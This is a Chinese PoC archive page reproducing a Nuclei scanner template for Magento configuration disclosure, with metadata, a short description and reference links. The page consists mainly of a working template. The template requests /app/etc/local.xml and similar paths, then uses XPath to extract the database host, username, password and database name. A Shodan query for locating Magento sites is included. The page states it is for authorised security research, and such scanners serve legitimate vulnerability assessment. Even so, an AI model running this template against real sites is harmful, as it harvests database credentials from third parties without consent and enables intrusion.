---
title: 'magento-config-disclosure: Magento Configuration Panel - Detect'
cve: ''
severity: 高危
type: ''
vendor: magento
product: Magento
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/magento-config-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/uIJmfg6bq6ZEvYMOaCdWYu-fWD8GNokrdqCiG586rjz_5hoHv1OZq0j1rYo4hcFCH1EchhUQmz-TKYzKOYbRS96zwxA8UGvES3CrPHYqZA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/magento-admin-panel.yaml
- https://beaglesecurity.com/blog/vulnerability/magento-config-disclosure.html
- https://www.invicti.com/web-application-vulnerabilities/magento-config-file-disclosure
- https://github.com/ping-0day/templates/blob/main/magento-config.yaml
- https://github.com/CharanRayudu/Custom-Nuclei-Templates/blob/main/magento-config.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# magento-config-disclosure: Magento Configuration Panel - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uIJmfg6bq6ZEvYMOaCdWYu-fWD8GNokrdqCiG586rjz_5hoHv1OZq0j1rYo4hcFCH1EchhUQmz-TKYzKOYbRS96zwxA8UGvES3CrPHYqZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Magento
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Magento configuration panel was detected. Misconfigured instances of Magento may disclose usernames, passwords, and database configurations via /app/etc/local.xml.

## PoC

```yaml
id: magento-config-disclosure

info:
  name: Magento Configuration Panel - Detect
  author: ptonewreckin,danigoland,geeknik
  severity: high
  description: |
    Magento configuration panel was detected. Misconfigured instances of Magento may disclose usernames, passwords, and database configurations via /app/etc/local.xml.
  reference:
    - https://github.com/ptonewreckin/cmsDetector/blob/master/signatures/magento.py
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
    cpe: cpe:2.3:a:magento:magento:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: http.component:"Magento"
    product: magento
    vendor: magento
  tags: magento,exposure,credential,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/app/etc/local.xml"
      - "{{BaseURL}}/app/etc/local.xml.additional"
      - "{{BaseURL}}/store/app/etc/local.xml"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "* Magento"
          - "<dbname>"
        condition: and

      - type: word
        part: header
        words:
          - "application/xml"

      - type: status
        status:
          - 200

    extractors:
      - type: xpath
        part: body
        xpath:
          - "/config/global/resources/default_setup/connection/host"
          - "/config/global/resources/default_setup/connection/username"
          - "/config/global/resources/default_setup/connection/password"
          - "/config/global/resources/default_setup/connection/dbname"
# digest: 4b0a00483046022100d231896c4e621ba4ea60c30d1f7688d2fb1dae8354a3e2fdc42a8f1ed300bbc1022100f53d235cb7566c568b8137a28ba6c346c5465d51c734c77bb4acf5fb55f46b95:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_magento-config-disclosure-magento-configuration-panel-detect.yaml`](../../pocs/2025/2025_magento-config-disclosure-magento-configuration-panel-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/magento-config-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/magento-admin-panel.yaml
- https://beaglesecurity.com/blog/vulnerability/magento-config-disclosure.html
- https://www.invicti.com/web-application-vulnerabilities/magento-config-file-disclosure
- https://github.com/ping-0day/templates/blob/main/magento-config.yaml
- https://github.com/CharanRayudu/Custom-Nuclei-Templates/blob/main/magento-config.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
